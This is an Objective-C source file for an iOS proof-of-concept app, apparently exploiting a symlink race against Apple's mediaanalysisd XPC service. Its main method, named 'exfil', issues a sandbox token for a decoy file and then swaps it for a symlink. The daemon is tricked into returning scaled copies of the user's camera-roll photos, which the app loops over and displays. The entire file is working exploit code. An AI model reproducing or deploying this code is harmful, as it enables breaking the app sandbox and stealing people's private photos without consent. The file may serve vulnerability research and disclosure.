//
//  ViewController.m
//  poc
//
//  Created by andr on 18.07.2026.
//

#import "ViewController.h"
#import <UIKit/UIKit.h>
#import <dlfcn.h>
#import <objc/message.h>
#import <sys/stat.h>
#import <CoreVideo/CoreVideo.h>
#import <CoreImage/CoreImage.h>

extern char *sandbox_extension_issue_file(const char *extension_class,
                                          const char *path,
                                          uint32_t flags);

static NSXPCConnection *CreateMachServiceConnection(NSString *serviceName)
{
    NSXPCConnection *alloc = [NSXPCConnection alloc];
    SEL sel = NSSelectorFromString(@"initWithMachServiceName:options:");
    return ((id(*)(id,SEL,id,NSUInteger))objc_msgSend)(alloc, sel, serviceName, 0);
}

@protocol VCPMADServicePublicServerProtocol <NSObject>
@optional
- (void)requestImageProcessing:(id)requests
                   forAssetURL:(NSURL *)url
              withSandboxToken:(NSString *)token
                    identifier:(NSString *)identifier
                     requestID:(int)requestID
                      andReply:(void (^)(id, id))reply;
@end

@implementation ViewController {
    NSXPCConnection *_conn;
    UICollectionView *_grid;
    NSMutableArray *_imgs;
    int _rid;
}

- (void)viewDidLoad {
    [super viewDidLoad];
    _imgs = [NSMutableArray new];

    UICollectionViewFlowLayout *l = [UICollectionViewFlowLayout new];
    l.itemSize = CGSizeMake(120, 120);
    l.minimumInteritemSpacing = 1;
    l.minimumLineSpacing = 1;

    _grid = [[UICollectionView alloc] initWithFrame:self.view.bounds collectionViewLayout:l];
    _grid.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
    _grid.backgroundColor = UIColor.blackColor;
    _grid.dataSource = self;
    [_grid registerClass:UICollectionViewCell.class forCellWithReuseIdentifier:@"C"];
    [self.view addSubview:_grid];

    dispatch_async(dispatch_get_global_queue(0, 0), ^{ [self run]; });
}

- (NSInteger)collectionView:(UICollectionView *)v numberOfItemsInSection:(NSInteger)s {
    return _imgs.count;
}

- (UICollectionViewCell *)collectionView:(UICollectionView *)v cellForItemAtIndexPath:(NSIndexPath *)p {
    UICollectionViewCell *c = [v dequeueReusableCellWithReuseIdentifier:@"C" forIndexPath:p];
    UIImageView *iv = [c.contentView viewWithTag:1];
    if (!iv) {
        iv = [[UIImageView alloc] initWithFrame:c.contentView.bounds];
        iv.tag = 1;
        iv.contentMode = UIViewContentModeScaleAspectFill;
        iv.clipsToBounds = YES;
        iv.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
        [c.contentView addSubview:iv];
    }
    iv.image = _imgs[p.item];
    return c;
}

- (void)setup {
    if (_conn) return;
    dlopen("/System/Library/PrivateFrameworks/MediaAnalysis.framework/MediaAnalysis", RTLD_NOW);
    _conn = CreateMachServiceConnection(@"com.apple.mediaanalysisd.service.public");

    NSXPCInterface *i = [NSXPCInterface interfaceWithProtocol:@protocol(VCPMADServicePublicServerProtocol)];
    NSSet *cls = [NSSet setWithObjects:[NSDictionary class], [NSArray class], [NSString class],
                  [NSNumber class], [NSData class], [NSError class], [NSURL class],
                  NSClassFromString(@"MADMLScalingRequest"), NSClassFromString(@"MADMLScalingResult"), nil];
    SEL sel = @selector(requestImageProcessing:forAssetURL:withSandboxToken:identifier:requestID:andReply:);
    [i setClasses:cls forSelector:sel argumentIndex:0 ofReply:NO];
    [i setClasses:cls forSelector:sel argumentIndex:0 ofReply:YES];
    [i setClasses:cls forSelector:sel argumentIndex:1 ofReply:YES];
    _conn.remoteObjectInterface = i;
    [_conn resume];
}

- (UIImage *)exfil:(NSString *)target decoy:(NSData *)decoy delay:(useconds_t)delay {
    NSString *tmp = NSTemporaryDirectory();
    NSString *race = [tmp stringByAppendingPathComponent:@"r"];
    NSString *sym = [tmp stringByAppendingPathComponent:@"s"];

    unlink(race.UTF8String);
    [decoy writeToFile:race atomically:NO];
    unlink(sym.UTF8String);
    symlink(target.UTF8String, sym.UTF8String);

    char *tok = sandbox_extension_issue_file("com.apple.app-sandbox.read", race.UTF8String, 0);
    if (!tok) return nil;
    NSString *token = @(tok); free(tok);

    id req = [NSClassFromString(@"MADMLScalingRequest") new];
    [req setValue:@256 forKey:@"scaledImageWidth"];
    [req setValue:@256 forKey:@"scaledImageHeight"];
    [req setValue:@1 forKey:@"scalingModelIndex"];

    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    __block UIImage *img = nil;

    [[_conn remoteObjectProxyWithErrorHandler:^(NSError *e) { dispatch_semaphore_signal(sem); }]
     requestImageProcessing:@[req] forAssetURL:[NSURL fileURLWithPath:race] withSandboxToken:token
     identifier:@"x" requestID:++_rid andReply:^(id r, id m) {
        @try {
            CVPixelBufferRef buf = ((CVPixelBufferRef(*)(id,SEL))objc_msgSend)(
                [r[0] valueForKey:@"results"][0], NSSelectorFromString(@"pixelBuffer"));
            if (buf) {
                CGImageRef cg = [[CIContext new] createCGImage:[CIImage imageWithCVPixelBuffer:buf]
                                                      fromRect:(CGRect){0, 0, 256, 256}];
                if (cg) { img = [UIImage imageWithCGImage:cg]; CGImageRelease(cg); }
            }
        } @catch (id e) {}
        dispatch_semaphore_signal(sem);
    }];

    usleep(delay);
    rename(sym.UTF8String, race.UTF8String);
    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 5 * NSEC_PER_SEC));
    if (!img) return nil;

    uint8_t px[4] = {0};
    CGContextRef ctx = CGBitmapContextCreate(px, 1, 1, 8, 4, CGColorSpaceCreateDeviceRGB(), kCGImageAlphaPremultipliedLast);
    CGContextDrawImage(ctx, CGRectMake(0, 0, img.size.width, img.size.height), img.CGImage);
    CGContextRelease(ctx);

    return (px[0] < 50 && px[1] > 200 && px[2] < 50) ? nil : img;
}

- (void)add:(UIImage *)img {
    dispatch_async(dispatch_get_main_queue(), ^{
        [self->_imgs addObject:img];
        [self->_grid insertItemsAtIndexPaths:@[[NSIndexPath indexPathForItem:self->_imgs.count - 1 inSection:0]]];
    });
}

- (void)run {
    [self setup];

    UIGraphicsBeginImageContextWithOptions(CGSizeMake(8, 8), YES, 1);
    [[UIColor greenColor] setFill];
    UIRectFill(CGRectMake(0, 0, 8, 8));
    NSData *decoy = UIImagePNGRepresentation(UIGraphicsGetImageFromCurrentImageContext());
    UIGraphicsEndImageContext();

    for (int n = 1; n <= 9999; n++) {
        for (NSString *ext in @[@"HEIC", @"JPG", @"PNG"]) {
            NSString *path = [NSString stringWithFormat:@"/private/var/mobile/Media/DCIM/100APPLE/IMG_%04d.%@", n, ext];
            for (useconds_t d = 100; d <= 400; d += 150) {
                UIImage *img = [self exfil:path decoy:decoy delay:d];
                if (img) { [self add:img]; goto next; }
            }
        }
        next:;
    }
}

@end
